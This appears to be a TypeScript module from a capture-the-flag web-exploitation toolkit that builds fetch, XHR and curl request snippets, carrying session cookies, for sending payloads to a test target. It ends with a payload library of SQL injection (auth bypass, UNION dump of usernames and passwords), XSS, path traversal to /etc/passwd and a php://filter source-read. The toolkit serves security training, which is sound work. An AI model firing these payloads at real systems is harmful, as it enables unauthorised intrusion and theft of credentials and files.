/**
 * Generic HTTP request-command builder. Pure and offline: it only *builds* the fetch snippet, the
 * curl command and the exact bytes they would send, to paste against a target you are allowed to
 * test. Find The Flag never sends a request anywhere (no CORS, no third party).
 *
 * This is the shared engine for the web-exploitation tools: the fetch runs same-origin from the
 * target page's console, so it carries the current session (cookies) — which is what makes browser
 * exploitation practical. The SQL-injection generator layers its sqlmap/WAF specifics on top of the
 * primitives exported here (e.g. shellQuote) instead of duplicating the request assembly.
 */

export type HttpMethod = 'GET' | 'POST' | 'PUT' | 'PATCH' | 'DELETE';
/** How the non-GET parameters are carried. GET always uses a query string. */
export type BodyPreset = 'form' | 'json' | 'multipart';
/** How the payload value is encoded before it goes on the wire. */
export type SlotEncoding = 'component' | 'url' | 'raw' | 'base64';
/** Composable response cleaners, applied in this order inside the console pipeline. */
export type Cleaner = 'stripTags' | 'collapseWs' | 'decodeEntities' | 'jsonPretty';

export interface Param {
  key: string;
  value: string;
}

export interface RequestSpec {
  method: HttpMethod;
  url: string;
  /** How non-GET params are encoded (ignored for GET, which always builds a query string). */
  body: BodyPreset;
  /** The ordinary parameters (already plain, not encoded). */
  params: Param[];
  /** The name of the parameter that carries the payload. */
  slot: string;
  /** The payload value for the slot (plain; encoding is applied per emitter). */
  slotValue: string;
  slotEncoding: SlotEncoding;
  /** Additional request headers. */
  headers: Param[];
  /** Send the current session cookies (fetch credentials: "include"). */
  credentials: boolean;
  /** Response cleaners composed into the console pipeline. */
  cleaners: Cleaner[];
  /** Optional: extract the first match of this regex from the response. */
  regex?: string;
}

const PLACEHOLDER_URL = 'https://target.example/item.php';

const CONTENT_TYPE: Record<BodyPreset, string | null> = {
  form: 'application/x-www-form-urlencoded',
  json: 'application/json',
  multipart: null, // the browser sets multipart/form-data with its own boundary
};

// --------------------------------------------------------------------------- encoding primitives

/** UTF-8 → base64 (btoa is defined in browsers and in Node ≥ 16). */
function toBase64(s: string): string {
  return btoa(unescape(encodeURIComponent(s)));
}

/** Strict percent-encoding: everything but the ASCII alphanumerics becomes %XX of its UTF-8 bytes. */
function strictUrlEncode(s: string): string {
  return encodeURIComponent(s).replace(
    /[!'()*\-._~]/g,
    (c) => `%${c.charCodeAt(0).toString(16).toUpperCase()}`,
  );
}

/** Apply the slot encoding to the payload value. */
export function encodeSlot(value: string, enc: SlotEncoding): string {
  switch (enc) {
    case 'component':
      return encodeURIComponent(value);
    case 'url':
      return strictUrlEncode(value);
    case 'base64':
      return toBase64(value);
    case 'raw':
      return value;
  }
}

// --------------------------------------------------------------------------- the bytes on the wire

export interface Wire {
  /** The full request line target (URL, with the query string for GET). */
  url: string;
  /** The request body as a literal string, or null when there is none / it is multipart. */
  body: string | null;
  /** The Content-Type that will be sent, or null (multipart: the browser fills it in). */
  contentType: string | null;
  /** Multipart field list, when body is multipart. */
  multipart?: Param[];
}

/** One ordinary form/query pair, value percent-encoded the normal way. */
function pair(p: Param): string {
  return `${encodeURIComponent(p.key)}=${encodeURIComponent(p.value)}`;
}

function slotPair(spec: RequestSpec): string {
  return `${encodeURIComponent(spec.slot)}=${encodeSlot(spec.slotValue, spec.slotEncoding)}`;
}

/** All params + the slot as encoded `a=1&b=2&slot=...` pairs (for form body / query string). */
function encodedPairs(spec: RequestSpec): string {
  return [...spec.params.map(pair), slotPair(spec)].join('&');
}

/** The JSON object literal sent as the body (the slot carries its encoded string value). */
function jsonObject(spec: RequestSpec): Record<string, string> {
  const obj: Record<string, string> = {};
  for (const p of spec.params) obj[p.key] = p.value;
  obj[spec.slot] =
    spec.slotEncoding === 'raw' ? spec.slotValue : encodeSlot(spec.slotValue, spec.slotEncoding);
  return obj;
}

function urlWithQuery(spec: RequestSpec): string {
  const base = spec.url.trim() || PLACEHOLDER_URL;
  const sep = base.includes('?') ? '&' : '?';
  return `${base}${sep}${encodedPairs(spec)}`;
}

/** Exactly what would go on the wire (shown so a mis-escape is visible, not debugged blind). */
export function wire(spec: RequestSpec): Wire {
  if (spec.method === 'GET') {
    return { url: urlWithQuery(spec), body: null, contentType: null };
  }
  const url = spec.url.trim() || PLACEHOLDER_URL;
  if (spec.body === 'json') {
    return { url, body: JSON.stringify(jsonObject(spec)), contentType: CONTENT_TYPE.json };
  }
  if (spec.body === 'multipart') {
    const multipart = [
      ...spec.params,
      {
        key: spec.slot,
        value:
          spec.slotEncoding === 'raw'
            ? spec.slotValue
            : encodeSlot(spec.slotValue, spec.slotEncoding),
      },
    ];
    return { url, body: null, contentType: null, multipart };
  }
  return { url, body: encodedPairs(spec), contentType: CONTENT_TYPE.form };
}

// ------------------------------------------------- readable slot expression for fetch / xhr

/** A JS expression for the slot value that stays editable in the snippet (the raw payload is
 * visible, wrapped in the encoder), plus whether it is a call or a plain literal to fold in. */
function slotJs(spec: RequestSpec): { expr: boolean; code: string } {
  const q = JSON.stringify(spec.slotValue);
  switch (spec.slotEncoding) {
    case 'component':
      return { expr: true, code: `encodeURIComponent(${q})` };
    case 'base64':
      return { expr: true, code: `btoa(${q})` };
    case 'url':
      return { expr: false, code: strictUrlEncode(spec.slotValue) };
    case 'raw':
      return { expr: false, code: spec.slotValue };
  }
}

/** Build a JS string expression: `prefix` + the slot, keeping the payload readable when possible. */
function concatSlot(prefix: string, spec: RequestSpec): string {
  const s = slotJs(spec);
  return s.expr ? `${JSON.stringify(prefix)} + ${s.code}` : JSON.stringify(prefix + s.code);
}

/** `a=1&b=2&slot=` — the encoded non-slot pairs plus the slot key, ready to concat the payload. */
function pairsPrefix(spec: RequestSpec): string {
  const other = spec.params.map(pair).join('&');
  return `${other ? `${other}&` : ''}${encodeURIComponent(spec.slot)}=`;
}

// --------------------------------------------------------------------------- response cleaners

const CLEAN_STEP: Record<Cleaner, string> = {
  stripTags: `t = t.replace(/<[^>]+>/g, " ");`,
  collapseWs: `t = t.replace(/\\s+/g, " ").trim();`,
  decodeEntities: `t = t.replace(/&nbsp;/g," ").replace(/&amp;/g,"&").replace(/&lt;/g,"<").replace(/&gt;/g,">").replace(/&quot;/g,'"').replace(/&#0?39;/g,"'");`,
  jsonPretty: `try { t = JSON.stringify(JSON.parse(t), null, 2); } catch (e) { void e; }`,
};

/** The `clean(t)` helper for the console pipeline, or null when there is nothing to clean. */
function cleanFn(spec: RequestSpec): string | null {
  const steps = spec.cleaners.map((c) => `  ${CLEAN_STEP[c]}`);
  const rx = spec.regex?.trim();
  if (rx) {
    const safe = rx.replace(/\//g, '\\/');
    steps.push(`  const m = t.match(/${safe}/);`, `  return m ? (m[1] ?? m[0]) : "(no match)";`);
  } else {
    steps.push(`  return t;`);
  }
  if (!spec.cleaners.length && !rx) return null;
  return `const clean = (t) => {\n${steps.join('\n')}\n}`;
}

/** The tail `.then(r => r.text()).then(t => console.log(...))`, using clean() when present. */
function responsePipeline(hasClean: boolean): string {
  const log = hasClean ? 'clean(t)' : 't.length, t.slice(0, 2000)';
  return `.then(r => r.text())\n  .then(t => console.log(${log}));`;
}

// --------------------------------------------------------------------------- fetch snippet

function headersObject(spec: RequestSpec, wired: Wire): string {
  const entries: string[] = [];
  if (wired.contentType) entries.push(`"Content-Type": ${JSON.stringify(wired.contentType)}`);
  for (const h of spec.headers)
    entries.push(`${JSON.stringify(h.key)}: ${JSON.stringify(h.value)}`);
  return entries.length ? `{ ${entries.join(', ')} }` : '';
}

/** A browser-console fetch() snippet. Run it from your own target's page, not from here. */
export function fetchSnippet(spec: RequestSpec): string {
  const wired = wire(spec);
  const clean = cleanFn(spec);
  const pre = clean ? `${clean};\n\n` : '';
  const pipeline = responsePipeline(clean !== null);

  const init: string[] = [];
  if (spec.method !== 'GET') init.push(`  method: ${JSON.stringify(spec.method)},`);
  if (spec.credentials) init.push(`  credentials: "include",`);
  const headers = headersObject(spec, wired);
  if (headers) init.push(`  headers: ${headers},`);

  if (spec.method === 'GET') {
    const base = spec.url.trim() || PLACEHOLDER_URL;
    const sep = base.includes('?') ? '&' : '?';
    const urlExpr = concatSlot(`${base}${sep}${pairsPrefix(spec)}`, spec);
    const body = init.length ? `, {\n${init.join('\n')}\n}` : '';
    return `${pre}fetch(${urlExpr}${body})\n  ${pipeline}`;
  }

  if (spec.body === 'multipart' && wired.multipart) {
    const fd = ['const fd = new FormData();'];
    for (const p of spec.params)
      fd.push(`fd.append(${JSON.stringify(p.key)}, ${JSON.stringify(p.value)});`);
    const s = slotJs(spec);
    fd.push(
      `fd.append(${JSON.stringify(spec.slot)}, ${s.expr ? s.code : JSON.stringify(s.code)});`,
    );
    init.push(`  body: fd,`);
    return `${pre}${fd.join('\n')}\nfetch(${JSON.stringify(wired.url)}, {\n${init.join('\n')}\n})\n  ${pipeline}`;
  }

  if (spec.body === 'json') {
    init.push(`  body: JSON.stringify(${JSON.stringify(jsonObject(spec))}),`);
  } else {
    init.push(`  body: ${concatSlot(pairsPrefix(spec), spec)},`);
  }
  return `${pre}fetch(${JSON.stringify(wired.url)}, {\n${init.join('\n')}\n})\n  ${pipeline}`;
}

// --------------------------------------------------------------------------- curl command

/** Shell-quote a value for a single-quoted argument. Shared with the SQLi command builder. */
export function shellQuote(s: string): string {
  return `'${s.replace(/'/g, `'\\''`)}'`;
}

/** The matching curl command. --data-urlencode lets curl encode, so plain values go in verbatim. */
export function curlCommand(spec: RequestSpec): string {
  const url = spec.url.trim() || PLACEHOLDER_URL;
  const parts: string[] = ['curl -s'];
  if (spec.method === 'GET') parts.push('-G');
  else if (spec.method !== 'POST') parts.push(`-X ${spec.method}`);

  const wired = wire(spec);
  if (wired.contentType && spec.body !== 'multipart' && spec.method !== 'GET') {
    parts.push(`-H ${shellQuote(`Content-Type: ${wired.contentType}`)}`);
  }
  for (const h of spec.headers) parts.push(`-H ${shellQuote(`${h.key}: ${h.value}`)}`);

  parts.push(shellQuote(url));

  if (spec.method !== 'GET' && spec.body === 'json') {
    parts.push(`--data ${shellQuote(JSON.stringify(jsonObject(spec)))}`);
  } else if (spec.method !== 'GET' && spec.body === 'multipart') {
    for (const p of spec.params) parts.push(`-F ${shellQuote(`${p.key}=${p.value}`)}`);
    parts.push(`-F ${shellQuote(`${spec.slot}=${curlSlotValue(spec)}`)}`);
  } else {
    for (const p of spec.params)
      parts.push(`--data-urlencode ${shellQuote(`${p.key}=${p.value}`)}`);
    parts.push(`--data-urlencode ${shellQuote(`${spec.slot}=${curlSlotValue(spec)}`)}`);
  }

  if (spec.credentials) parts.push(`-b ${shellQuote('session=YOUR_COOKIE')}`);
  // Wrap onto readable lines.
  return parts.join(' \\\n  ');
}

/** For curl, --data-urlencode encodes for us, so pass the plain payload — except base64, which is
 * a transformed value curl must send as-is. */
function curlSlotValue(spec: RequestSpec): string {
  return spec.slotEncoding === 'base64' ? encodeSlot(spec.slotValue, 'base64') : spec.slotValue;
}

// --------------------------------------------------------------------------- XHR variant

/** An XMLHttpRequest variant, for consoles / contexts where fetch is awkward. */
export function xhrSnippet(spec: RequestSpec): string {
  const wired = wire(spec);
  const clean = cleanFn(spec);
  const pre = clean ? `${clean};\n\n` : '';
  const logArg = clean
    ? 'clean(x.responseText)'
    : 'x.responseText.length, x.responseText.slice(0, 2000)';
  const openUrl =
    spec.method === 'GET'
      ? concatSlot(
          `${spec.url.trim() || PLACEHOLDER_URL}${(spec.url.trim() || PLACEHOLDER_URL).includes('?') ? '&' : '?'}${pairsPrefix(spec)}`,
          spec,
        )
      : JSON.stringify(wired.url);
  const lines = [
    `const x = new XMLHttpRequest();`,
    `x.open(${JSON.stringify(spec.method)}, ${openUrl});`,
  ];
  if (spec.credentials) lines.push(`x.withCredentials = true;`);
  if (wired.contentType && spec.method !== 'GET') {
    lines.push(`x.setRequestHeader("Content-Type", ${JSON.stringify(wired.contentType)});`);
  }
  for (const h of spec.headers)
    lines.push(`x.setRequestHeader(${JSON.stringify(h.key)}, ${JSON.stringify(h.value)});`);
  lines.push(`x.onload = () => console.log(${logArg});`);
  const s = slotJs(spec);
  if (spec.method === 'GET') {
    lines.push(`x.send();`);
  } else if (spec.body === 'multipart' && wired.multipart) {
    lines.unshift(
      `const fd = new FormData();`,
      ...spec.params.map((p) => `fd.append(${JSON.stringify(p.key)}, ${JSON.stringify(p.value)});`),
      `fd.append(${JSON.stringify(spec.slot)}, ${s.expr ? s.code : JSON.stringify(s.code)});`,
    );
    lines.push(`x.send(fd);`);
  } else if (spec.body === 'json') {
    lines.push(`x.send(${JSON.stringify(wired.body)});`);
  } else {
    lines.push(`x.send(${concatSlot(pairsPrefix(spec), spec)});`);
  }
  return `${pre}${lines.join('\n')}`;
}

// --------------------------------------------------------------------------- payload library

export interface LibEntry {
  id: string;
  label: string;
  value: string;
  /** Pointer to the dedicated FTF tool that goes deeper on this family. */
  deeper?: string;
}

/** A compact starter library. For real depth use the dedicated tools (sqli-generator, xss-workshop). */
export const PAYLOAD_LIBRARY: LibEntry[] = [
  {
    id: 'sqli-auth',
    label: "SQLi · auth bypass  ' OR 1=1-- ",
    value: `' OR 1=1-- `,
    deeper: 'sqli-generator',
  },
  {
    id: 'sqli-union',
    label: 'SQLi · UNION leak',
    value: `zzz' UNION SELECT username,password FROM users-- -`,
    deeper: 'sqli-generator',
  },
  {
    id: 'xss-img',
    label: 'XSS · <img onerror>',
    value: `<img src=x onerror=alert(1)>`,
    deeper: 'xss-workshop',
  },
  {
    id: 'xss-script',
    label: 'XSS · <script>',
    value: `<script>alert(1)</script>`,
    deeper: 'xss-workshop',
  },
  { id: 'lfi-passwd', label: 'Path traversal · /etc/passwd', value: `../../../../etc/passwd` },
  {
    id: 'lfi-dots',
    label: 'Path traversal · ....// bypass',
    value: `....//....//....//etc/passwd`,
  },
  {
    id: 'lfi-php',
    label: 'LFI · php://filter base64',
    value: `php://filter/convert.base64-encode/resource=index.php`,
  },
];

export function libEntry(id: string): LibEntry | undefined {
  return PAYLOAD_LIBRARY.find((e) => e.id === id);
}
